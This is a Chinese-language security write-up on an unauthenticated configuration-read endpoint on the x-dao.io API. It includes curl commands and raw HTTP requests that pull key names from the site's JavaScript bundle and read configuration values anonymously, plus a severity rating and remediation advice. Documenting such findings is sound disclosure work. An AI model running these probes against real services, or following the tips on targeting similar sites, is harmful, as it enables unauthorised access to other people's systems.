# x-dao.io POST /api/sys-config/{KEY} 路由级未鉴权读取系统配置

## 原理

Web3 前端（SPA）在 bundle 里直接调用 `POST /api/sys-config/<KEY>` 拉运行期配置。
该路由**没有挂任何认证中间件**，而不是"某个鉴权分支漏判"：

- 不带 Authorization
- 带 `Authorization: Bearer garbage.token.value`
- 带本人有效 JWT（能正常回读自己钱包地址）

三种情况均返回**完全相同**的配置行，说明处理链里根本没有校验身份的环节。

返回体同时泄露数据库自增 `id` 与内部中文 `remarks` 字段：

```json
{"code":0,"data":{"id":1,"key":"RELEASE_POOL_CLAIM_DETAIL_LIMIT","value":"200","remarks":"释放池明细领取条数限制"}}
```

服务端另有 **key 白名单**：未知 key 统一返回 `400 SYS_CONFIG_KEY_UNSUPPORTED`，且不存在列表/枚举接口。
因此实际危害面 = 白名单内的配置项 × 能从外部拿到的 key 名（当前仅前端 bundle 里的一处调用）。

## 前置条件

- 目标可达：`https://api.x-dao.io`（HTTP/2 / TLS）。
- 无需任何账号、Token、Cookie。
- 需要至少一个真实 key 名：从前端 bundle（如 `dapp-main-<hash>.js`）里 grep `sys-config/`，或从业务接口回显里取；**不要猜**。
- 本机若有 mitmproxy / 企业代理，建议加 `--noproxy '*'`，避免代理页造成假阴性。

## 复现步骤

### 1) 从 bundle 取 key（决定能不能打）

```bash
# 取 index.html 引用的 chunk 名（hash 会变，必须现取）
curl -sS --noproxy '*' https://www.x-dao.io/ | grep -oE 'assets/[^"'"'"']+\.js'

# 在业务主 chunk 里找真实调用（实测 80 个 chunk 中仅 1 处）
curl -sS --noproxy '*' https://www.x-dao.io/assets/dapp-main-<hash>.js \
  | grep -oE 'sys-config/[A-Za-z0-9_]+'
```

### 2) 匿名读取

```http
POST /api/sys-config/RELEASE_POOL_CLAIM_DETAIL_LIMIT HTTP/2
Host: api.x-dao.io
Origin: https://www.x-dao.io
Referer: https://www.x-dao.io/
Content-Type: application/json
Content-Length: 2

{}
```

实测回显：

```http
HTTP/2 200
{"code":0,"data":{"id":1,"key":"RELEASE_POOL_CLAIM_DETAIL_LIMIT","value":"200","remarks":"释放池明细领取条数限制"}}
```

`Origin` / `Referer` 非必需（命令行不带也 200），加上只为贴近浏览器流量。

### 3) 身份无关性对照（关键定性步骤）

a) 无效 token：

```http
POST /api/sys-config/RELEASE_POOL_CLAIM_DETAIL_LIMIT HTTP/2
Host: api.x-dao.io
Authorization: Bearer garbage.token.value
Content-Type: application/json

{}
```

→ 仍 `200`、同内容。若该路由有鉴权中间件，这里应当 401/403，且必然先触发签名校验。

b) 本人有效 JWT：先用自备钱包走 SIWE 登录 `POST /api/auth/login` 拿 token（用该 token 调
`/api/performance` 能回读到自己的钱包地址，以此证明 token 确实有效），再打同一请求 → 仍 `200`、同内容。

三种身份（无 / 假 / 真）结果一致 ⇒ **路由级未鉴权**。

### 4) 白名单边界与阴性对照

```bash
# 未知 key → 400 白名单拒绝（不是 404，说明路由存在）
curl -sS --noproxy '*' -X POST 'https://api.x-dao.io/api/sys-config/THIS_KEY_DOES_NOT_EXIST' \
  -H 'Content-Type: application/json' --data '{}'
# → HTTP 400 {"code":400,"error":"SYS_CONFIG_KEY_UNSUPPORTED","message":"Sys config key is not supported"}

# 路径形态对照
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' -X POST 'https://api.x-dao.io/api/sys-config'   # 404
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*' -X POST 'https://api.x-dao.io/api/sys-config/'  # 404
curl -sS -o /dev/null -w '%{http_code}\n' --noproxy '*'      'https://api.x-dao.io/api/sys-config/X'   # 405
```

## 判据

| 现象 | 含义 |
|---|---|
| 匿名 POST（body `{}`）200，返回 `{id,key,value,remarks}` | 该 key 可未鉴权读取 |
| 加假 token / 加真 token 结果字节一致 | 路由级未鉴权（非分支漏判） |
| 未知 key → 400 `SYS_CONFIG_KEY_UNSUPPORTED` | 服务端存在 key 白名单，路由本身是通的 |
| `/api/sys-config` 与带尾斜杠 → 404；GET → 405 | 只接受 `POST /api/sys-config/<key>` 形态 |
| 返回 `remarks` 为内部中文备注、含数据库 `id` | 额外泄露内部字段命名与表结构信息 |
| value 仅为 UI 分页条数等非敏感项 | low（信息泄露面） |
| 白名单内含费率/出款阈值/签名者地址/RPC key/第三方 secret | 按实际泄露内容上调 high+ |

## 定级说明

本实例定 **low** 的原因**不是**"接口没危害"，而是两侧同时受限：

1. key 白名单挡住了任意 key 读取；
2. 当前唯一能从前端拿到的 key 只对应 UI 分页条数。

但它证明了一条**匿名可用、与身份完全无关**的配置读取通道。一旦白名单扩到敏感配置（费率、出款参数、
签名者地址、RPC/第三方 key），任意人无需登录即可直接取值——属于"机制上通、面上还没见血"，
后续打同类目标时应优先补齐 key 名清单（bundle 全量 grep + 业务接口回显 + 历史版本 bundle 对比）。

## 常见失败 / 假阴性原因

1. **用 GET** → `405`，误判成接口不存在；该路由只接受 POST。
2. **GET/POST 路径少写尾段或带尾斜杠** → `404`。正确形态只有 `/api/sys-config/<KEY>`。
3. **猜 key** → 统一 `400 SYS_CONFIG_KEY_UNSUPPORTED`，这**不代表路由不存在**，必须换成真实 key 再试。
4. **没带 JSON body** → 可能 400/415；实测 `--data '{}'` + `Content-Type: application/json` 即可。
5. **只试匿名就下结论**：必须补"假 token / 真 token"两种对照，才能区分"路由无鉴权"和"仅匿名分支漏判"。
6. **走本地代理**：可能拿到代理页或 403，造成假阴性；加 `--noproxy '*'`。
7. **bundle hash 用旧的**：旧 chunk 会 404，必须从当前首页重新取 hash。

## 处置建议

- 给 `/api/sys-config/**` 挂统一认证中间件；若确需前端匿名可读，改为**显式的公开 key 白名单**，而不是"整条路由放行"。
- 敏感配置（费率、出款、地址、密钥）与 UI 开关分表分接口，敏感项永不返回明文。
- 审计访问日志，排查是否已有针对该路径的 key 枚举/批量拉取行为。